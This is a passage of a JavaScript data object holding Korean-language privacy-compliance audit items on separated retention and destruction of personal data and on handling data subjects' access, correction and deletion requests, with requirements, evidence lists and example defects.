            "<strong>요구사항(3.4.2):</strong> 다른 법령에 따라 보존해야 하는 개인정보는 법 제21조 제1항 단서·제3항에 따라 최소 항목만 <strong>분리보관</strong>하고, 보존기간이 끝나면 파기한다. 분리보관은 '파기 면제'가 아니라 '보관 방법의 제한'이다.",
            "<strong>휴면 개념 주의:</strong> '1년 이상 미이용 시 파기·분리보관'하던 구 개인정보 유효기간제(구 제39조의6)는 2020. 8. 5. 시행 데이터 3법 개정으로 삭제됐다. 지금은 파기 사유(보유기간 경과·목적 달성)가 있을 때만 파기하고, 분리보관 근거는 다른 법령의 보존 의무뿐이다.",
            "<strong>증적:</strong> 파기 계획·결과 보고서, 파기 대장, 분리보관 DB·테이블 목록, 보존 근거 법령.",
            "<strong>결함 판정 포인트:</strong> 보유기간 경과·탈퇴 회원 정보가 파기되지 않고 방치, 백업·로그에 개인정보가 무기한 잔존, 다른 법령상 보존 근거 없이 분리보관하거나 분리보관 없이 전체를 보존하는 경우 결함.",
            "<strong>결함 사례:</strong> 탈퇴 후 1년이 지난 회원의 이름·연락처가 운영 DB에 그대로 있거나, 파기했다고 보고했으나 백업 테이블에 남아 있는 경우."
          ]
        },
        {
          "name": "3.5.1~3.5.2 정보주체 권리 보장",
          "points": [
            "<strong>요구사항:</strong> 정보주체의 열람·정정·삭제·처리정지 요구를 접수·처리할 절차와 창구를 마련하고, <strong>10일 이내</strong> 조치 결과를 통지한다.",
            "<strong>확인 방법:</strong> 본인 확인 절차, 요구 접수·처리 대장, 처리 결과 통지 기록, 거부 시 사유·이의제기 안내.",
            "<strong>처리방침 연계:</strong> 권리 행사 방법·담당 부서·연락처를 처리방침과 서비스 화면에 안내한다.",
            "<strong>결함 판정 포인트:</strong> 권리 행사 창구가 없거나, 접수 후 10일을 초과해 처리하면서 지연 사유를 통지하지 않은 경우 결함.",
            "<strong>결함 사례:</strong> 회원 탈퇴만 가능하고 열람·정정 요구 절차가 없거나, 요구 접수 이력이 개인 메일로만 관리되어 대장이 없는 경우."
          ]
        }
      ]
    }
  ]
};
